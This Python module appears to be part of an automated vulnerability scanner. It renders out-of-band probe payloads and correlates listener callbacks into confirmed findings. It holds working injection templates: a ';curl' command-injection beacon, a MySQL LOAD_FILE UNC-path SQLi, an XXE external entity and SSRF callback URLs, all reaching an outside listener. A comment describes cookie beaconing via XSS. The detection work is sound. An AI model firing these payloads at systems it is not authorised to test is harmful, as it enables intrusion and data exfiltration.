"""Out-of-band (OOB) probe payloads and deterministic callback correlation.

Pairs with ``execution.oob_collaborator``. Each probe embeds a unique token in a callback
URL pointing at our listener and injects it into a request parameter using a family-
specific template (SSRF, OOB command execution, OOB SQLi, XXE). If the target is
vulnerable it reaches the listener; correlating the token we *sent* (recorded as an
``oob_probe`` observation) with the tokens the listener *received* yields a confirmed
finding with no LLM and effectively no false positives.

The functions here are pure: payload templating and token→finding correlation. Minting
tokens, sending requests and owning the listener live in the runner / orchestrator.
"""

from __future__ import annotations

from typing import Any
from urllib.parse import parse_qsl, urlparse

# Probe families and the vulnerability class each confirmed callback proves.
FAMILY_TO_CLASS = {
    "ssrf": "SSRF",
    "rce": "RCE",
    "sqli": "SQLi",
    "xxe": "XXE",
    "xss_exfil": "ReflectedXSS",  # a bot executed our XSS and beaconed its cookie back
}

CONFIRMED = "confirmed"

_CONFIDENCE = {
    "ssrf": 0.95,
    "rce": 0.97,
    "sqli": 0.9,
    "xxe": 0.93,
}

# Param-name hints that make a family worth probing on a given query parameter.
_URLISH = ("url", "uri", "link", "next", "redirect", "return", "callback", "webhook", "host", "domain", "site", "feed", "target", "dest", "proxy", "fetch", "image", "img", "load")
_IDISH = ("id", "uid", "idx", "no", "num", "pid", "cat", "page", "order", "sort")


def is_urlish_parameter(name: str) -> bool:
    lowered = str(name or "").lower()
    return any(token in lowered for token in _URLISH)


def is_absolute_url_value(value: str) -> bool:
    parsed = urlparse(str(value or "").strip())
    return parsed.scheme.lower() in {"http", "https"} and bool(parsed.netloc)


def family_payload(family: str, base_value: str, callback_url: str) -> str | None:
    """Render the injected parameter value for ``family`` embedding ``callback_url``.

    ``base_value`` is the benign original value (kept as a prefix where the payload appends
    to an existing value); ``callback_url`` is the fully-built listener URL carrying the
    unique token.
    """
    host = urlparse(callback_url).netloc or callback_url
    if family == "ssrf":
        # The parameter itself is treated as a URL by the target.
        return callback_url
    if family == "rce":
        # Append an OOB command that beacons back if shell metacharacters are honoured.
        return f"{base_value};curl -s {callback_url};"
    if family == "sqli":
        # MySQL UNC-path side-channel: DNS/HTTP-adjacent egress on a vulnerable stacked query.
        return f"{base_value}' AND LOAD_FILE(CONCAT('\\\\\\\\',(SELECT 1),'.{host}\\\\a'))-- -"
    if family == "xxe":
        # External-entity body; used when the request carries an XML content-type.
        return (
            f'<?xml version="1.0"?>'
            f'<!DOCTYPE r [<!ENTITY x SYSTEM "{callback_url}">]>'
            f"<r>&x;</r>"
        )
    return None


def _families_for_param(name: str, baseline_value: str = "", location: str = "query") -> list[str]:
    lowered = name.lower()
    if location == "raw" and "xml" in lowered:
        return ["xxe"]
    families: list[str] = []
    if is_urlish_parameter(lowered) or is_absolute_url_value(baseline_value):
        families.append("ssrf")
    families.append("rce")  # command injection can hide behind almost any parameter
    if lowered in {"id", "uid", "idx", "no", "num"} or lowered.endswith("_id") or any(tok in lowered for tok in _IDISH):
        families.append("sqli")
    # De-dupe while preserving priority order.
    seen: set[str] = set()
    ordered: list[str] = []
    for fam in families:
        if fam not in seen:
            seen.add(fam)
            ordered.append(fam)
    return ordered


def oob_probe_params_at(url: str, param: str, location: str, baseline_value: str, method: str = "GET") -> dict[str, Any] | None:
    """Build ``oob_probe`` params for a specific injection point (any param / body field)."""
    families = _families_for_param(param, baseline_value, location)
    if not families:
        return None
    return {
        "method": method,
        "url": url,
        "param": param,
        "location": location,
        "baseline_value": baseline_value or "1",
        "families": families,
    }



def build_oob_findings(probes: list[dict[str, Any]], received_tokens: set[str]) -> list[dict[str, Any]]:
    """Correlate sent ``oob_probe`` observations against received callback tokens.

    ``probes`` are observation dicts (``type == "oob_probe"``) each carrying ``token``,
    ``family`` and ``param``. Every probe whose token appeared in a callback becomes a
    confirmed finding for the family's vulnerability class. One finding per class (the
    highest-confidence witness), in the shape ``core.confirmation`` consumes.
    """
    best: dict[str, dict[str, Any]] = {}
    for probe in probes:
        token = str(probe.get("token", ""))
        family = str(probe.get("family", ""))
        if not token or token not in received_tokens or probe.get("control"):
            continue
        vuln_class = FAMILY_TO_CLASS.get(family)
        if not vuln_class:
            continue
        param = str(probe.get("param", ""))
        proof = ""
        if family == "rce":
            point = (param, probe.get("request_method"), probe.get("request_url"), probe.get("location"))
            matching = [
                item for item in probes
                if item.get("family") == "rce"
                and (str(item.get("param", "")), item.get("request_method"), item.get("request_url"), item.get("location")) == point
            ]
            controls = [item for item in matching if item.get("control")]
            callbacks = {str(item.get("token", "")) for item in matching if not item.get("control") and item.get("token") in received_tokens}
            if len(controls) != 1 or controls[0].get("token") in received_tokens or len(callbacks) < 2:
                continue
            proof = f" Control token {controls[0]['token']} received no callback; two attack tokens {', '.join(sorted(callbacks))} did."
        confidence = _CONFIDENCE.get(family, 0.9)
        current = best.get(vuln_class)
        if current is not None and current["confidence"] >= confidence:
            continue
        request = ""
        if probe.get("request_method") and probe.get("request_url"):
            request = (
                f" Sent {probe['request_method']} {probe['request_url']} with "
                f"{probe.get('location', 'query')} parameter {param!r}="
                f"{str(probe.get('injected_value', ''))[:500]!r}; "
                f"HTTP status {probe.get('response_status')}; callback token {token}."
            )
        best[vuln_class] = {
            "vuln_class": vuln_class,
            "status": CONFIRMED,
            "confidence": confidence,
            "rationale": (
                f"Out-of-band callback received for the {family.upper()} probe on parameter "
                f"'{param}', proving the target reached an attacker-controlled host.{proof}{request}"
            ),
            "signals": [f"oob_callback:{family}", f"param:{param}"],
            "source": "oob",
        }
    return list(best.values())
